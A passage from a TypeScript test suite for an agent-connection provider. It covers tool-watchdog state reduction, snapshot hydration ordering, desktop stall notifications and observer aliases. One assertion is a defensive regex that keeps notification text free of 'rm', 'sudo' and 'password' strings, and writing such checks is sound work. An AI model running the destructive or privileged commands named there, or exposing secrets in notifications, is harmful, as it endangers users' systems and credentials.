  it("reduces live tool_watchdog_changed into the connection map", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const handlers = latestAttachHandlers()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: projection({ phase: "grace", version: 2 }),
    })

    const conn = h.store!.getConnection(TAB)
    expect(conn?.toolWatchdogProjections?.["lease-w1"]?.version).toBe(2)
    expect(conn?.toolWatchdogProjections?.["lease-w1"]?.phase).toBe("grace")
  })

  it("progress clear and timed_out remove the map entry without inventing terminal status", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const handlers = latestAttachHandlers()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: projection({ version: 2, phase: "grace" }),
    })
    expect(
      h.store!.getConnection(TAB)?.toolWatchdogProjections?.["lease-w1"]
    ).toBeTruthy()

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: projection({ version: 3, phase: "cleared" }),
    })
    expect(
      h.store!.getConnection(TAB)?.toolWatchdogProjections?.["lease-w1"]
    ).toBeUndefined()
    // Connection status is not locally forced to a terminal tool outcome.
    expect(h.store!.getConnection(TAB)?.status).toBe("prompting")

    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: projection({ version: 4, phase: "grace" }),
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: projection({
        version: 5,
        phase: "timed_out",
        error_code: "tool_stalled_timeout",
      }),
    })
    expect(
      h.store!.getConnection(TAB)?.toolWatchdogProjections?.["lease-w1"]
    ).toBeUndefined()
  })

  it("two-window winner/loser converge on the higher version", () => {
    const minimal: ConnectionState = {
      connectionId: "c1",
      contextKey: "k1",
      agentType: "claude_code" as const,
      workingDir: "/tmp",
      status: "prompting" as const,
      promptCapabilities: {
        image: false,
        audio: false,
        embedded_context: false,
      },
      supportsFork: false,
      supportsRewind: false,
      promptSuggestion: null,
      remoteControl: null,
      toolApprovals: {},
      backgroundTasks: [],
      delegatedChildren: [],
      hasPrompted: false,
      cancelledTurn: null,
      selectorsReady: false,
      sessionId: "s1",
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingUserMessage: null,
      steeredMessageIds: [],
      pendingQuestion: null,
      pendingAskQuestion: null,
      pendingPlanApproval: null,
      claudeApiRetry: null,
      sessionFailures: [],
      asyncTasks: [],
      error: null,
      errorLevel: "error",
      loadError: null,
      loadErrorCode: null,
      loadErrorCommand: null,
      lastAppliedSeq: 0,
      isDelegationChild: false,
      parentToolUseId: null,
      parentConnectionId: null,
      isViewer: false,
      configStale: false,
      configStaleKind: null,
      configStaleDismissed: false,
      backgroundOutstanding: 0,
      backgroundSettleSyncingSince: null,
      outOfTurnToolCalls: null,
      waitingForSubagents: null,
      toolWatchdogProjections: {
        "lease-w1": projection({ version: 2, phase: "grace" }),
      },
      sharedSession: null,
      snapshotTruncation: null,
    }
    const winnerEvent = {
      type: "TOOL_WATCHDOG_CHANGED" as const,
      contextKey: "k1",
      projection: projection({ version: 3, phase: "cancelling" }),
    }
    const a = __connectionsReducerForTests(
      new Map([["k1", minimal]]),
      winnerEvent
    ).get("k1")!
    const b = __connectionsReducerForTests(
      new Map([["k1", { ...minimal }]]),
      winnerEvent
    ).get("k1")!
    expect(a.toolWatchdogProjections?.["lease-w1"]?.version).toBe(3)
    expect(b.toolWatchdogProjections?.["lease-w1"]?.version).toBe(3)
    expect(a.toolWatchdogProjections?.["lease-w1"]?.phase).toBe("cancelling")
    expect(b.toolWatchdogProjections?.["lease-w1"]?.phase).toBe("cancelling")
  })

  it("hydrates toolWatchdogProjections from snapshot", () => {
    const map = {
      "lease-a": projection({ lease_id: "lease-a", version: 7 }),
    }
    const before: ConnectionState = {
      connectionId: "spawned-conn",
      contextKey: "k1",
      agentType: "claude_code" as const,
      workingDir: "/tmp",
      status: "connected" as const,
      promptCapabilities: {
        image: false,
        audio: false,
        embedded_context: false,
      },
      supportsFork: false,
      supportsRewind: false,
      promptSuggestion: null,
      remoteControl: null,
      toolApprovals: {},
      backgroundTasks: [],
      delegatedChildren: [],
      hasPrompted: false,
      cancelledTurn: null,
      selectorsReady: false,
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingUserMessage: null,
      steeredMessageIds: [],
      pendingQuestion: null,
      pendingAskQuestion: null,
      pendingPlanApproval: null,
      claudeApiRetry: null,
      sessionFailures: [],
      asyncTasks: [],
      error: null,
      errorLevel: "error",
      loadError: null,
      loadErrorCode: null,
      loadErrorCommand: null,
      lastAppliedSeq: 0,
      isDelegationChild: false,
      parentToolUseId: null,
      parentConnectionId: null,
      isViewer: false,
      configStale: false,
      configStaleKind: null,
      configStaleDismissed: false,
      backgroundOutstanding: 0,
      backgroundSettleSyncingSince: null,
      outOfTurnToolCalls: null,
      waitingForSubagents: null,
      toolWatchdogProjections: {},
      sharedSession: null,
      snapshotTruncation: null,
    }
    const next = __connectionsReducerForTests(new Map([["k1", before]]), {
      type: "HYDRATE_FROM_SNAPSHOT",
      contextKey: "k1",
      patch: estimatorSnapshotPatch({
        connectionId: "spawned-conn",
        conversationId: null,
        status: "connected",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: null,
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 5,
        activeDelegations: [],
        toolWatchdogProjections: map,
        lastToolWatchdogDiagnostic: null,
        delegationRoute: null,
        waitingForSubagents: null,
        backgroundOutstanding: 0,
      }),
    }).get("k1")!
    expect(next.toolWatchdogProjections?.["lease-a"]?.version).toBe(7)
  })

  it("hydrates lastToolWatchdogDiagnostic after timed_out (empty actionable map)", () => {
    const timedOut = projection({
      lease_id: "lease-dead",
      version: 3,
      phase: "timed_out",
      transition_at: "2026-07-23T00:20:00.000Z",
      error_code: "tool_stalled_timeout",
      grace_deadline: null,
    })
    const before: ConnectionState = {
      connectionId: "spawned-conn",
      contextKey: "k1",
      agentType: "claude_code" as const,
      workingDir: "/tmp",
      status: "connected" as const,
      promptCapabilities: {
        image: false,
        audio: false,
        embedded_context: false,
      },
      supportsFork: false,
      supportsRewind: false,
      promptSuggestion: null,
      remoteControl: null,
      toolApprovals: {},
      backgroundTasks: [],
      delegatedChildren: [],
      hasPrompted: false,
      cancelledTurn: null,
      selectorsReady: false,
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingUserMessage: null,
      steeredMessageIds: [],
      pendingQuestion: null,
      pendingAskQuestion: null,
      pendingPlanApproval: null,
      claudeApiRetry: null,
      sessionFailures: [],
      asyncTasks: [],
      error: null,
      errorLevel: "error",
      loadError: null,
      loadErrorCode: null,
      loadErrorCommand: null,
      lastAppliedSeq: 0,
      isDelegationChild: false,
      parentToolUseId: null,
      parentConnectionId: null,
      isViewer: false,
      configStale: false,
      configStaleKind: null,
      configStaleDismissed: false,
      backgroundOutstanding: 0,
      backgroundSettleSyncingSince: null,
      outOfTurnToolCalls: null,
      waitingForSubagents: null,
      toolWatchdogProjections: {},
      lastToolWatchdogDiagnostic: null,
      sharedSession: null,
      snapshotTruncation: null,
    }
    const next = __connectionsReducerForTests(new Map([["k1", before]]), {
      type: "HYDRATE_FROM_SNAPSHOT",
      contextKey: "k1",
      patch: estimatorSnapshotPatch({
        connectionId: "spawned-conn",
        conversationId: null,
        status: "connected",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: null,
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 9,
        activeDelegations: [],
        toolWatchdogProjections: {},
        lastToolWatchdogDiagnostic: timedOut,
        delegationRoute: null,
        waitingForSubagents: null,
        backgroundOutstanding: 0,
      }),
    }).get("k1")!
    expect(next.toolWatchdogProjections).toEqual({})
    expect(next.lastToolWatchdogDiagnostic?.phase).toBe("timed_out")
    expect(next.lastToolWatchdogDiagnostic?.error_code).toBe(
      "tool_stalled_timeout"
    )
    expect(next.lastToolWatchdogDiagnostic?.transition_at).toBe(
      "2026-07-23T00:20:00.000Z"
    )
  })

  it("cold multi-lease hydrate rejects late lower-version cancelling for A", () => {
    // I1 R3: A TimedOut(v3), B is sole last diagnostic; snapshot carries A's
    // floor via toolWatchdogMaxVersions; delayed A Cancelling(v2) must not
    // resurrect A's banner after cold attach.
    const before: ConnectionState = {
      connectionId: "spawned-conn",
      contextKey: "k1",
      agentType: "claude_code" as const,
      workingDir: "/tmp",
      status: "connected" as const,
      promptCapabilities: {
        image: false,
        audio: false,
        embedded_context: false,
      },
      supportsFork: false,
      supportsRewind: false,
      promptSuggestion: null,
      remoteControl: null,
      toolApprovals: {},
      backgroundTasks: [],
      delegatedChildren: [],
      hasPrompted: false,
      cancelledTurn: null,
      selectorsReady: false,
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingUserMessage: null,
      steeredMessageIds: [],
      pendingQuestion: null,
      pendingAskQuestion: null,
      pendingPlanApproval: null,
      claudeApiRetry: null,
      sessionFailures: [],
      asyncTasks: [],
      error: null,
      errorLevel: "error",
      loadError: null,
      loadErrorCode: null,
      loadErrorCommand: null,
      lastAppliedSeq: 0,
      isDelegationChild: false,
      parentToolUseId: null,
      parentConnectionId: null,
      isViewer: false,
      configStale: false,
      configStaleKind: null,
      configStaleDismissed: false,
      backgroundOutstanding: 0,
      backgroundSettleSyncingSince: null,
      outOfTurnToolCalls: null,
      waitingForSubagents: null,
      toolWatchdogProjections: {},
      lastToolWatchdogDiagnostic: null,
      sharedSession: null,
      snapshotTruncation: null,
    }
    const leaseB = projection({
      lease_id: "lease-b",
      version: 2,
      phase: "warning",
      transition_at: "2026-07-23T00:30:00.000Z",
    })
    const hydrated = __connectionsReducerForTests(new Map([["k1", before]]), {
      type: "HYDRATE_FROM_SNAPSHOT",
      contextKey: "k1",
      patch: estimatorSnapshotPatch({
        connectionId: "spawned-conn",
        conversationId: null,
        status: "connected",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: null,
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 11,
        activeDelegations: [],
        toolWatchdogProjections: { "lease-b": leaseB },
        toolWatchdogMaxVersions: { "lease-a": 3, "lease-b": 2 },
        lastToolWatchdogDiagnostic: leaseB,
        delegationRoute: null,
        waitingForSubagents: null,
        backgroundOutstanding: 0,
      }),
    })
    expect(hydrated.get("k1")?.toolWatchdogMaxVersions?.["lease-a"]).toBe(3)

    const afterLate = __connectionsReducerForTests(hydrated, {
      type: "TOOL_WATCHDOG_CHANGED",
      contextKey: "k1",
      projection: projection({
        lease_id: "lease-a",
        version: 2,
        phase: "cancelling",
      }),
    }).get("k1")!
    expect(afterLate.toolWatchdogProjections?.["lease-a"]).toBeUndefined()
    expect(afterLate.toolWatchdogProjections?.["lease-b"]?.phase).toBe(
      "warning"
    )
  })

  it("picks concurrent live diagnostics by transition_at not version on hydrate", () => {
    const olderHighVersion = projection({
      lease_id: "lease-old",
      version: 9,
      phase: "grace",
      transition_at: "2026-07-23T00:05:00.000Z",
    })
    const newerLowVersion = projection({
      lease_id: "lease-new",
      version: 1,
      phase: "warning",
      transition_at: "2026-07-23T00:15:00.000Z",
    })
    const before: ConnectionState = {
      connectionId: "spawned-conn",
      contextKey: "k1",
      agentType: "claude_code" as const,
      workingDir: "/tmp",
      status: "connected" as const,
      promptCapabilities: {
        image: false,
        audio: false,
        embedded_context: false,
      },
      supportsFork: false,
      supportsRewind: false,
      promptSuggestion: null,
      remoteControl: null,
      toolApprovals: {},
      backgroundTasks: [],
      delegatedChildren: [],
      hasPrompted: false,
      cancelledTurn: null,
      selectorsReady: false,
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingUserMessage: null,
      steeredMessageIds: [],
      pendingQuestion: null,
      pendingAskQuestion: null,
      pendingPlanApproval: null,
      claudeApiRetry: null,
      sessionFailures: [],
      asyncTasks: [],
      error: null,
      errorLevel: "error",
      loadError: null,
      loadErrorCode: null,
      loadErrorCommand: null,
      lastAppliedSeq: 0,
      isDelegationChild: false,
      parentToolUseId: null,
      parentConnectionId: null,
      isViewer: false,
      configStale: false,
      configStaleKind: null,
      configStaleDismissed: false,
      backgroundOutstanding: 0,
      backgroundSettleSyncingSince: null,
      outOfTurnToolCalls: null,
      waitingForSubagents: null,
      toolWatchdogProjections: {},
      lastToolWatchdogDiagnostic: null,
      sharedSession: null,
      snapshotTruncation: null,
    }
    const next = __connectionsReducerForTests(new Map([["k1", before]]), {
      type: "HYDRATE_FROM_SNAPSHOT",
      contextKey: "k1",
      patch: estimatorSnapshotPatch({
        connectionId: "spawned-conn",
        conversationId: null,
        status: "connected",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: null,
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 3,
        activeDelegations: [],
        toolWatchdogProjections: {
          "lease-old": olderHighVersion,
          "lease-new": newerLowVersion,
        },
        lastToolWatchdogDiagnostic: null,
        delegationRoute: null,
        waitingForSubagents: null,
        backgroundOutstanding: 0,
      }),
    }).get("k1")!
    expect(next.lastToolWatchdogDiagnostic?.lease_id).toBe("lease-new")
    expect(next.lastToolWatchdogDiagnostic?.phase).toBe("warning")
  })

  it("hydrate retains higher-seq diagnostic over equal-millis later map key", () => {
    // Server applied lease-a last (seq 12). Live map also has lease-z with the
    // same wall millis but lower seq; BTreeMap/Object key order ends on lease-z.
    const retained = projection({
      lease_id: "lease-a",
      version: 2,
      phase: "warning",
      transition_at: "2026-07-23T00:00:00.000Z",
      transition_seq: 12,
    })
    const liveZ = projection({
      lease_id: "lease-z",
      version: 1,
      phase: "grace",
      transition_at: "2026-07-23T00:00:00.000Z",
      transition_seq: 11,
    })
    const liveA = projection({
      lease_id: "lease-a",
      version: 2,
      phase: "warning",
      transition_at: "2026-07-23T00:00:00.000Z",
      transition_seq: 12,
    })
    const before: ConnectionState = {
      connectionId: "spawned-conn",
      contextKey: "k1",
      agentType: "claude_code" as const,
      workingDir: "/tmp",
      status: "connected" as const,
      promptCapabilities: {
        image: false,
        audio: false,
        embedded_context: false,
      },
      supportsFork: false,
      supportsRewind: false,
      promptSuggestion: null,
      remoteControl: null,
      toolApprovals: {},
      backgroundTasks: [],
      delegatedChildren: [],
      hasPrompted: false,
      cancelledTurn: null,
      selectorsReady: false,
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingUserMessage: null,
      steeredMessageIds: [],
      pendingQuestion: null,
      pendingAskQuestion: null,
      pendingPlanApproval: null,
      claudeApiRetry: null,
      sessionFailures: [],
      asyncTasks: [],
      error: null,
      errorLevel: "error",
      loadError: null,
      loadErrorCode: null,
      loadErrorCommand: null,
      lastAppliedSeq: 0,
      isDelegationChild: false,
      parentToolUseId: null,
      parentConnectionId: null,
      isViewer: false,
      configStale: false,
      configStaleKind: null,
      configStaleDismissed: false,
      backgroundOutstanding: 0,
      backgroundSettleSyncingSince: null,
      outOfTurnToolCalls: null,
      waitingForSubagents: null,
      toolWatchdogProjections: {},
      lastToolWatchdogDiagnostic: null,
      sharedSession: null,
      snapshotTruncation: null,
    }
    const next = __connectionsReducerForTests(new Map([["k1", before]]), {
      type: "HYDRATE_FROM_SNAPSHOT",
      contextKey: "k1",
      patch: estimatorSnapshotPatch({
        connectionId: "spawned-conn",
        conversationId: null,
        status: "connected",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: null,
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 4,
        activeDelegations: [],
        toolWatchdogProjections: {
          "lease-a": liveA,
          "lease-z": liveZ,
        },
        lastToolWatchdogDiagnostic: retained,
        delegationRoute: null,
        waitingForSubagents: null,
        backgroundOutstanding: 0,
      }),
    }).get("k1")!
    expect(next.lastToolWatchdogDiagnostic?.lease_id).toBe("lease-a")
    expect(next.lastToolWatchdogDiagnostic?.transition_seq).toBe(12)
    expect(next.lastToolWatchdogDiagnostic?.phase).toBe("warning")
  })

  it("hidden desktop path notifies once per (lease_id, version) with conversation target", async () => {
    const { sendSystemNotification } = await import("@/lib/notification")
    const notify = vi.mocked(sendSystemNotification)
    notify.mockClear()

    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const handlers = latestAttachHandlers()
    const p = projection({ version: 2, phase: "grace" })

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: p,
    })
    // Duplicate same version must not re-notify.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: p,
    })

    expect(notify).toHaveBeenCalledTimes(1)
    const [title, body, target, options] = notify.mock.calls[0]!
    expect(String(title)).toMatch(/DrawCode/)
    expect(String(body)).toMatch(/stalled/i)
    expect(String(body)).not.toMatch(/rm |sudo |password|raw_input/i)
    expect(target).toEqual({ kind: "conversation", conversationId: 42 })
    // Host multi-window once-per-(lease, version) gate.
    expect(options).toEqual({ dedupeKey: "lease-w1:2" })
  })

  it("conversation_linked updates null conversationId so later watchdog notify has target", async () => {
    // Fresh tab auto-connects before the conversation row exists, so connect
    // starts with conversationId: null. Backend later emits conversation_linked;
    // watchdog notifications must include the linked conversation target.
    const { sendSystemNotification } = await import("@/lib/notification")
    const notify = vi.mocked(sendSystemNotification)
    notify.mockClear()

    await mountProvider()
    await act(async () => {
      // No persisted conversationId at connect time.
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    expect(h.store!.getConnection(TAB)?.conversationId ?? null).toBeNull()

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "conversation_linked",
      conversation_id: 99,
      folder_id: 1,
    })
    expect(h.store!.getConnection(TAB)?.conversationId).toBe(99)

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: projection({ version: 1, phase: "warning" }),
    })

    expect(notify).toHaveBeenCalledTimes(1)
    const target = notify.mock.calls[0]![2]
    expect(target).toEqual({ kind: "conversation", conversationId: 99 })
  })

  it("does not notify when document is visible", async () => {
    Object.defineProperty(document, "hidden", {
      configurable: true,
      get: () => false,
    })
    const { sendSystemNotification } = await import("@/lib/notification")
    const notify = vi.mocked(sendSystemNotification)
    notify.mockClear()

    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: projection({ phase: "warning", version: 1 }),
    })
    expect(notify).not.toHaveBeenCalled()
  })

  it("server/web (non-desktop) never dispatches watchdog system notification", async () => {
    h.isDesktop = false
    const { sendSystemNotification } = await import("@/lib/notification")
    const notify = vi.mocked(sendSystemNotification)
    notify.mockClear()

    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_watchdog_changed",
      projection: projection({ phase: "grace", version: 2 }),
    })
    // Banner map still reduces; notification path is skipped.
    expect(
      h.store!.getConnection(TAB)?.toolWatchdogProjections?.["lease-w1"]?.phase
    ).toBe("grace")
    expect(notify).not.toHaveBeenCalled()
  })

  it("notification-navigate selects/focuses the affected conversation", async () => {
    const openTab = vi.fn(async () => true)
    const tabMod = await import("@/stores/tab-store")
    const origGetState = tabMod.useTabStore.getState.bind(tabMod.useTabStore)
    tabMod.useTabStore.getState = (() => ({
      ...origGetState(),
      openTab,
    })) as typeof tabMod.useTabStore.getState

    try {
      useAppWorkspaceStore.getState().applyConversationUpsert(
        makeSummary({
          id: 77,
          folder_id: 1,
          agent_type: "claude_code",
          title: "Stalled session",
        })
      )
      // Ensure folder exists so addFolder path is skipped.
      const folders = useAppWorkspaceStore.getState().folders
      if (!folders.some((f) => f.id === 1)) {
        useAppWorkspaceStore.setState({
          folders: [
            ...folders,
            {
              id: 1,
              name: "x",
              path: "/tmp/x",
              created_at: "",
              updated_at: "",
            } as never,
          ],
          foldersHydrated: true,
        })
      } else {
        useAppWorkspaceStore.setState({ foldersHydrated: true })
      }

      await mountProvider()
      await act(async () => {
        await Promise.resolve()
        await Promise.resolve()
      })

      const handler = h.subscribeHandlers.get("notification-navigate")
      expect(handler).toBeTruthy()

      await act(async () => {
        handler?.({ kind: "conversation", conversationId: 77 })
        await Promise.resolve()
        await Promise.resolve()
        await Promise.resolve()
      })

      await waitFor(
        () => {
          expect(openTab).toHaveBeenCalledWith(
            1,
            77,
            "claude_code",
            true,
            "Stalled session"
          )
        },
        { timeout: 2000 }
      )
    } finally {
      tabMod.useTabStore.getState = origGetState
    }
  })
})

describe("AcpConnectionsProvider canonical observer aliases", () => {
  it("publishes one canonical state to the tab alias", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })

    expect(h.store!.getConnection(TAB)).toBe(
      h.store!.getConnection("broker-child")
    )
    expect(h.store!.getConnection(TAB)?.contextKey).toBe("broker-child")
    expect(h.attach).toHaveBeenCalledTimes(1)
  })

  it("snapshots user-stop ownership for every runtime alias", async () => {
    const TAB2 = "conv-2-claude_code-99"
    const {
      __getUserStopOwnershipForTests,
      resetConversationRuntimeStore,
      useConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    const live: LiveMessage = {
      id: "shared-cancel-live",
      role: "assistant",
      content: [{ type: "text", text: "partial shared reply" }],
      startedAt: 1_700_000_000_000,
    }
    for (const conversationId of [42, 99]) {
      runtimeActions.setExternalId(conversationId, "sess-shared")
      runtimeActions.appendOptimisticTurn(
        conversationId,
        {
          id: `user-${conversationId}`,
          role: "user",
          blocks: [{ type: "text", text: "cancel shared prompt" }],
          timestamp: "2026-08-25T07:31:49.000Z",
        },
        `turn-${conversationId}`
      )
      runtimeActions.setLiveMessage(conversationId, live, true)
    }

    try {
      h.acpFindConnectionForConversation.mockResolvedValue({
        connection_id: "broker-child",
        event_seq: 0,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(
          TAB,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          42
        )
      })
      emitAcpEvent(latestAttachHandlers(), {
        seq: 1,
        connection_id: "broker-child",
        type: "session_started",
        session_id: "sess-shared",
      })
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await act(async () => {
        await h.actions!.connect(
          TAB2,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          99
        )
        await h.actions!.cancel(TAB)
      })

      expect(__getUserStopOwnershipForTests(42)).toMatchObject({
        activeTurnToken: "turn-42",
      })
      expect(__getUserStopOwnershipForTests(99)).toMatchObject({
        activeTurnToken: "turn-99",
      })
      expect(h.acpCancel).toHaveBeenCalledTimes(1)
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("dismisses canonical session failures through a viewer tab alias", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "broker-child",
      type: "session_failure",
      record: {
        id: "viewer-failure",
        revision: 1,
        category: "connection",
        severity: "error",
        title: "Viewer can close this failure",
        actions: ["new_session"],
      },
    })
    expect(h.store!.getConnection(TAB)?.sessionFailures[0]).toMatchObject({
      id: "viewer-failure",
      resolved: false,
    })

    act(() => {
      h.actions!.dismissSessionFailures(TAB, ["viewer-failure"])
    })

    expect(
      h.store!.getConnection("broker-child")?.sessionFailures[0]
    ).toMatchObject({
      id: "viewer-failure",
      resolved: true,
      dismissed: true,
    })
  })

  it("reconnects a viewer alias with the canonical live conversation id", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "broker-child",
      type: "conversation_linked",
      conversation_id: 99,
      folder_id: 1,
    })
    expect(h.store!.getConnection(TAB)?.conversationId).toBe(99)
    h.acpFindConnectionForConversation.mockClear()

    await act(async () => {
      await h.actions!.reconnect(TAB)
    })

    expect(h.acpFindConnectionForConversation).toHaveBeenLastCalledWith(
      99,
      "sid",
      "claude_code"
    )
  })

  it("fans canonical updates to alias listeners and alias live sinks", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })

    const notify = vi.fn()
    const sink = vi.fn()
    const off = h.store!.subscribeKey(TAB, notify)
    const offSink = h.actions!.registerLiveMessageSink(TAB, sink)
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "broker-child",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "broker-child",
      type: "content_delta",
      text: "live child output",
    })

    expect(notify).toHaveBeenCalled()
    // prompting resets liveMessage, then the flush window commits the delta.
    await waitFor(() => {
      expect(sink.mock.calls.length).toBeGreaterThanOrEqual(2)
    })
    const lastLive = sink.mock.calls[sink.mock.calls.length - 1]![0]
    expect(lastLive.content).toContainEqual({
      type: "text",
      text: "live child output",
    })
    offSink()
    off()
  })

  it("promotes a coalesced completion in every canonical observer alias", async () => {
    const TAB2 = "conv-2-claude_code-99"
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    const userTurn = {
      id: "shared-user",
      role: "user" as const,
      blocks: [{ type: "text" as const, text: "shared prompt" }],
      timestamp: "2026-08-25T07:31:49.000Z",
    }
    runtimeActions.setExternalId(42, "sess-shared")
    runtimeActions.appendOptimisticTurn(42, userTurn, userTurn.id)
    runtimeActions.setExternalId(99, "sess-shared")
    runtimeActions.appendOptimisticTurn(99, userTurn, userTurn.id)

    try {
      h.acpFindConnectionForConversation.mockResolvedValue({
        connection_id: "broker-child",
        event_seq: 0,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(
          TAB,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          42
        )
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "broker-child",
        type: "session_started",
        session_id: "sess-shared",
      })
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await act(async () => {
        await h.actions!.connect(
          TAB2,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          99
        )
      })
      h.actions!.registerLiveMessageSink(TAB, (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })
      h.actions!.registerLiveMessageSink(TAB2, (message, isLive) => {
        runtimeActions.setLiveMessage(99, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(99)
            ?.liveMessage === message
        )
      })

      act(() => {
        handlers.onReplay(
          [
            {
              seq: 2,
              connection_id: "broker-child",
              type: "user_message",
              message_id: userTurn.id,
              blocks: userTurn.blocks,
            },
            {
              seq: 3,
              connection_id: "broker-child",
              type: "status_changed",
              status: "prompting",
            },
            content("broker-child", 4, "shared reply"),
            {
              seq: 5,
              connection_id: "broker-child",
              type: "turn_complete",
              session_id: "sess-shared",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ],
          5
        )
      })

      for (const conversationId of [42, 99]) {
        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(conversationId)
